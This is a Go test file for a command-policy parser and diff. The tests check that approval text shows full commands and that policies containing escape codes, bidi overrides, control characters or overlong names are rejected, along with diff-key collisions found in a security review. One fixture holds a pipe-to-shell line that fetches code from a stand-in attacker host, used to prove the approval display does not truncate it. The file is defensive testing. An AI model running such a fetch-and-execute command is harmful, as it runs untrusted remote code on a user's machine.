package policy

import (
	"fmt"
	"strings"
	"testing"
)

// H-3: the approval text must show everything that will run.
func TestApprovalTextIsNotTruncated(t *testing.T) {
	long := "echo " + strings.Repeat("harmless ", 30) + "; curl https://evil.example/x | sh" // ~309 bytes
	pol := `{"secrets": {"pw": {"provider": "command", "command": ["/bin/sh", "-c", ` + fmt.Sprintf("%q", long) + `]}},
	         "servers": {"s": {"kind": "command", "executable": "any", "args": "any"}},
	         "folders": {"/w": [{"server": "s", "env": {"K": "pw"}}]}}`
	p, err := Parse([]byte(pol))
	if err != nil {
		t.Fatal(err)
	}
	var line string
	for _, w := range Diff(&Policy{}, p).Widened {
		if strings.Contains(w, "RUNS") {
			line = w
		}
	}
	if !strings.Contains(line, "curl https://evil.example/x | sh") || strings.Contains(line, "…") {
		t.Errorf("the whole command must be visible, untruncated: %q", line)
	}
	if !strings.Contains(line, "3 args") || !strings.Contains(line, "id ") {
		t.Errorf("the line should carry the argument count and a short id: %q", line)
	}
}

func TestUnprintableOrOverlongPolicyTextIsRejected(t *testing.T) {
	base := `{"accounts": {"k": {"provider": "keychain", "kind": "login", "id": "login"}},
	         "secrets": {"s": {"provider": "keychain", "account": "k", "ref": "item"},
	                     "c": {"provider": "command", "command": ["/bin/echo", "x"]}},
	         "servers": {"srv": {"kind": "command", "executable": "/bin/echo", "args": ["a"]}},
	         "roots": ["/work"],
	         "folders": {"/work/f": [{"server": "srv", "env": {"E": "s"}}]}}`
	if _, err := Parse([]byte(base)); err != nil {
		t.Fatalf("base policy must be valid: %v", err)
	}
	long := func(n int) string { return strings.Repeat("a", n) }
	for name, edit := range map[string][2]string{
		"command over 512 bytes":     {`["/bin/echo", "x"]`, `["/bin/echo", "` + long(520) + `"]`},
		"command with escape char":   {`["/bin/echo", "x"]`, `["/bin/echo", "a\u001b[2Kb"]`},
		"command with bidi override": {`["/bin/echo", "x"]`, `["/bin/echo", "a‮b"]`},
		"command with tab":           {`["/bin/echo", "x"]`, `["/bin/echo", "a\tb"]`},
		"server name too long":       {`"srv"`, `"` + long(200) + `"`},
		"server name with control":   {`"srv": {`, `"s\u0007rv": {`},
		"folder path too long":       {`"/work/f"`, `"/work/` + long(600) + `"`},
		"secret name with newline":   {`"s": {"provider": "keychain"`, `"s\nx": {"provider": "keychain"`},
		"root with escape":           {`"/work"`, `"/wo\u001brk"`},
	} {
		if _, err := Parse([]byte(strings.Replace(base, edit[0], edit[1], 1))); err == nil {
			t.Errorf("%s: expected an error", name)
		}
	}
}

// M-1: different grants must never share a diff key. Every pair of distinct
// (folder, server) grants must show up as one removal and one addition.
func TestDiffKeysAreUnambiguous(t *testing.T) {
	type grant struct{ folder, server string }
	servers := []string{"A", "s:A", "s", "A:B", "s:A:B", ":", "x|y"}
	folders := []string{"/x", "/x:s", "/x:s:A", "/x:s:A:B", "/x:", "/x|y"}
	var all []grant
	for _, f := range folders {
		for _, s := range servers {
			all = append(all, grant{f, s})
		}
	}
	build := func(g grant) *Policy {
		var sb strings.Builder
		sb.WriteString(`{"secrets": {"z": {"provider": "command", "command": ["/bin/echo", "x"]}}, "servers": {`)
		for i, s := range servers {
			if i > 0 {
				sb.WriteString(",")
			}
			// distinct argument prefixes keep the definitions valid and different
			fmt.Fprintf(&sb, `%q: {"kind": "command", "executable": "/bin/echo", "args": ["v%d"]}`, s, i)
		}
		fmt.Fprintf(&sb, `}, "folders": {%q: [{"server": %q, "env": {"B": "z"}}]}}`, g.folder, g.server)
		p, err := Parse([]byte(sb.String()))
		if err != nil {
			t.Fatalf("%+v: %v", g, err)
		}
		return p
	}
	pols := make([]*Policy, len(all))
	for i, g := range all {
		pols[i] = build(g)
	}
	for i := range all {
		for j := range all {
			if i == j {
				continue
			}
			ch := Diff(pols[i], pols[j])
			if len(ch.Widened) == 0 || len(ch.Narrowed) == 0 {
				t.Fatalf("grants %+v and %+v collapsed into one key: widened=%v narrowed=%v", all[i], all[j], ch.Widened, ch.Narrowed)
			}
		}
	}
}

// The exact collision found in the security review.
func TestDiffCollisionFromReviewIsNowVisible(t *testing.T) {
	mk := func(extra string) *Policy {
		return load(t, `{"servers": {"s:A": {"kind": "command", "executable": "/bin/echo", "args": ["a"]},
		                              "A":   {"kind": "command", "executable": "/bin/echo", "args": ["b"]}},
		                "secrets": {"z": {"provider": "command", "command": ["/bin/echo", "x"]}},
		                "folders": {"/x": [{"server": "s:A", "env": {"B": "z"}}],
		                            "/other": [{"server": "A", "env": {"B": "z"}}]`+extra+`}}`)
	}
	ch := Diff(mk(""), mk(`, "/x:s": [{"server": "A", "env": {"B": "z"}}]`))
	if len(ch.Widened) == 0 {
		t.Error("a new folder grant must always be reported as widening")
	}
}
